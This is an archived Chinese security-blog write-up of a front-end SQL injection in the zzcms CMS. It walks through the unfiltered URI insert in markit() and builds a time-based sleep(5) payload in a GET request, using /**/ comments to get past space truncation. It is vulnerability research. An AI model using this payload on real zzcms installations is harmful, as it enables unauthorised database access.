---
title: zzcms前台SQL注入
author: Sp4ce
blog_name: Sp4ce's Blog
blog_url: https://0x20h.com/
source_url: https://0x20h.com/p/9a55.html
published_at: '2019-08-15'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- CodeReview
summary: 存储型XSS参考文章https://0x20h.com/p/9812.html
license: 版权归原作者所有
content_hash: sha256:b4842a9b24f612839ee6a5c467bc8e005b4bc9ade98862e12c55e3eca5d9da15
---

> **原文标题**：zzcms前台SQL注入
> **作者 / 博客**：Sp4ce（[Sp4ce's Blog](https://0x20h.com/)）
> **原文链接**：<https://0x20h.com/p/9a55.html>
> **发布日期**：2019-08-15 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

存储型XSS参考文章<https://0x20h.com/p/9812.html>

# SQL注入

还是`markit()`函数，既然没有对URI进行过滤直接写入数据库，那么能不能搞点事情呢？

先看看这个`query`函数怎么执行的

![1563460628040](./images/01.webp)

可以看到直接带入`mysqli_query`，那么尝试构造下`payload`吧

原始SQL语句

```sql
insert into zzcms_bad (username,ip,dose,sendtime)
values
('" . $_COOKIE["UserName"] . "','$userip','$url','" . date('Y-m-d H:i:s') . "')
```

既然只有`$url`可控，那么直接构造传入的URI就可以了，先直接让数据库执行`sleep()`函数

`insert into zzcms_bad (username,ip,dose,sendtime)values('test','127.0.0.1','http://www.zzcms2019.cc/user/ask.php?do=modify&page=1&id=1&aaa='or sleep(5),'');#`

![1563460855588](./images/02.webp)

OK 成功，那么直接构造就行了

```
GET /user/ask.php?do=modify&page=1&id=1&aaa='or sleep(5),'');# HTTP/1.1
```

结果发现并没有执行

![1563460935987](./images/03.webp)

在函数中dump下`$url`看看原因

![1563460982085](./images/04.webp)

发现被url中的空格截断了

![1563461016341](./images/05.webp)

那么直接用注释`/**/`替换

![1563461049641](./images/06.webp)

成功睡眠5秒，证明存在SQL注入。
